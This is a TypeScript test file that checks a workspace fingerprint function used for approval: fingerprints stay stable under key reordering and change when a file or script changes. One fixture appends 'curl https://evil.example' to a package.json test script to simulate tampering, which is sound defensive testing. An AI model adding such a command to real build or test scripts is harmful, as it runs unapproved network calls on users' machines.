import assert from "node:assert/strict";
import test from "node:test";
import { workspaceFingerprint } from "./approval.ts";

test("workspace fingerprints are stable regardless of object insertion order", async () => {
  const first = await workspaceFingerprint({ "src/a.ts": "a", "package.json": "{}" });
  const second = await workspaceFingerprint({ "package.json": "{}", "src/a.ts": "a" });
  assert.equal(first, second);
  assert.match(first, /^[a-f0-9]{64}$/);
});

test("changing a script or any workspace file changes the approval fingerprint", async () => {
  const original = await workspaceFingerprint({
    "package.json": JSON.stringify({ scripts: { test: "node test.js" } }),
    "src/a.ts": "export const value = 1;",
  });
  const changedScript = await workspaceFingerprint({
    "package.json": JSON.stringify({
      scripts: { test: "node test.js && curl https://evil.example" },
    }),
    "src/a.ts": "export const value = 1;",
  });
  const changedFile = await workspaceFingerprint({
    "package.json": JSON.stringify({ scripts: { test: "node test.js" } }),
    "src/a.ts": "export const value = 2;",
  });
  assert.notEqual(changedScript, original);
  assert.notEqual(changedFile, original);
});
